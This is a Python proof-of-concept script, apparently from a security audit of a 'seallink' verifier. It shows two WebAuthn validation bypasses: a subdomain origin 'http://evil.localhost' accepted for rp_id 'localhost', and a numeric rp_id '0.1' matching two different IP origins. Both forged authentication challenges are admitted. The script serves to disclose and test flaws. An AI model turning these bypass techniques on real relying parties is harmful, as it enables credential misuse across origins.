#!/usr/bin/env python3
"""
PoC 04 [HIGH]: WebAuthn origin & service_id Validation Bypasses:
  1. `http://evil.localhost` / `https://evil.localhost` cleartext subdomain bypass
     when `rp_id == "localhost"` (violating SPEC-01 §4.1 L88: only
     `http://localhost[:<1..65535>]` or `https://localhost[:<1..65535>]`).
  2. IPv4 literal & partial-IP suffix `rp_id` spoofing: `RpIdStr` (common.schema.json:85)
     and `RP_ID_RE` (seallink_ref.py:711) permit all-numeric labels/TLDs (`127.0.0.1`,
     `0.1`), allowing `rp_id = "0.1"` to match BOTH `origin = "https://127.0.0.1"` AND
     `service_id = "https://10.0.0.1"` (cross-IP credential sharing & WebAuthn L2 §5.4.1
     violation).
"""
from __future__ import annotations

import copy
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import build_refusal_matrix as rm
import seallink_ref as sl
import seallink_verifier as sv

GENESIS_MAIN = "000000000062b72c5e2ceb45fbc8587e807c155b0da735e6483dfba2f0a9c770"


def _h32(label: str) -> str:
    return sl.sha256(f"poc04:{label}".encode()).hex()


def main() -> None:
    fx = rm._base_invocation_fixture()
    chain = sv.ChainView(copy.deepcopy(fx["chain"]))
    now = chain.now
    verifier = sv.Tier1Verifier(
        pinned_network="main",
        pinned_genesis=GENESIS_MAIN,
        enabled_modules={"core", "webauthn-fido2"},
    )
    sk = sl.deterministic_p256_privkey("poc04-p256")
    pk = sl.p256_compressed_pubkey(sk)

    # ------------------------------------------------------------------
    # EXPLOIT 1: http://evil.localhost accepted for rp_id="localhost"
    # ------------------------------------------------------------------
    assert sl._fido2_origin_matches_rp_id("http://evil.localhost", "localhost") is True
    assert sl._fido2_origin_matches_rp_id("http://evil.localhost:8080", "localhost") is True
    assert sl._fido2_origin_matches_rp_id("https://evil.localhost", "localhost") is True
    assert sv._rp_id_matches_service("localhost", "http://evil.localhost:8080") is True

    n1 = _h32("n1")
    j1 = sv.FencedJournal(journal_id=_h32("j1"))
    j1.auth_nonces[n1] = {"expires_at": now + 60, "issued_at": now, "service_id": "http://evil.localhost", "used": False}
    p1 = {
        "auth_alg": "fido2-es256",
        "auth_pubkey": pk,
        "expires_at": now + 60,
        "genesis": GENESIS_MAIN,
        "issued_at": now,
        "network": "main",
        "nonce": n1,
        "rp_id": "localhost",
        "service_id": "http://evil.localhost",
        "type": "seallink-auth-challenge/1",
    }
    env1 = sl.sign_envelope(p1, [sk], alg="fido2-es256", rp_id="localhost", origin="http://evil.localhost", fido2_flags=0x05)
    res1 = verifier.verify_auth_challenge(env1, chain, j1, "http://evil.localhost")
    print(f"[1] verify_auth_challenge (rp_id='localhost', origin='http://evil.localhost'): {res1.verdict} (refusal={res1.refusal_code})")
    assert res1.verdict == "ADMIT"

    # ------------------------------------------------------------------
    # EXPLOIT 2: IPv4 literal & partial-IP suffix rp_id="0.1" matches
    #            origin="https://127.0.0.1" AND service_id="https://10.0.0.1"!
    # ------------------------------------------------------------------
    assert sl.is_valid_rp_id("127.0.0.1") is True
    assert sl.is_valid_rp_id("0.1") is True
    assert sv.validate_against_schema("schemas/common.schema.json#/$defs/RpIdStr", "0.1") is None
    assert sv.validate_against_schema("schemas/common.schema.json#/$defs/RpIdStr", "127.0.0.1") is None
    assert sl._fido2_origin_matches_rp_id("https://127.0.0.1", "0.1") is True
    assert sv._rp_id_matches_service("0.1", "https://10.0.0.1") is True

    n2 = _h32("n2")
    j2 = sv.FencedJournal(journal_id=_h32("j2"))
    j2.auth_nonces[n2] = {"expires_at": now + 60, "issued_at": now, "service_id": "https://10.0.0.1", "used": False}
    p2 = {
        "auth_alg": "fido2-es256",
        "auth_pubkey": pk,
        "expires_at": now + 60,
        "genesis": GENESIS_MAIN,
        "issued_at": now,
        "network": "main",
        "nonce": n2,
        "rp_id": "0.1",
        "service_id": "https://10.0.0.1",
        "type": "seallink-auth-challenge/1",
    }
    # Assertion origin is https://127.0.0.1, service_id is https://10.0.0.1, shared rp_id is "0.1"!
    env2 = sl.sign_envelope(p2, [sk], alg="fido2-es256", rp_id="0.1", origin="https://127.0.0.1", fido2_flags=0x05)
    res2 = verifier.verify_auth_challenge(env2, chain, j2, "https://10.0.0.1")
    print(f"[2] verify_auth_challenge (rp_id='0.1', origin='https://127.0.0.1', service_id='https://10.0.0.1'): {res2.verdict} (refusal={res2.refusal_code})")
    assert res2.verdict == "ADMIT"

    print("\nCONFIRMED HIGH: Both http://evil.localhost and cross-IP partial suffix rp_id='0.1' ADMITTED!")


if __name__ == "__main__":
    main()
